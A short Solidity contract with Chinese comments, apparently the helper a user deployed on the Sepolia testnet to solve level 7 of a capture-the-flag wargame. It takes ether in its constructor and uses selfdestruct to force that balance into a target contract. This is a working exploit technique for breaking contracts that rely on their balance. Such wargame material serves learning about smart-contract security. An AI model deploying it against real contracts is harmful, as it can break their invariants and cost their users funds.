// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

// 用户在 Sepolia 上实际通关用的帮手（第 7 关），原样：
// constructor 装钱，boom 自毁把全部余额强行塞给目标。
contract SendMoney {
    constructor() payable {}

    function boom(address target) public {
        selfdestruct(payable(target));
    }
}
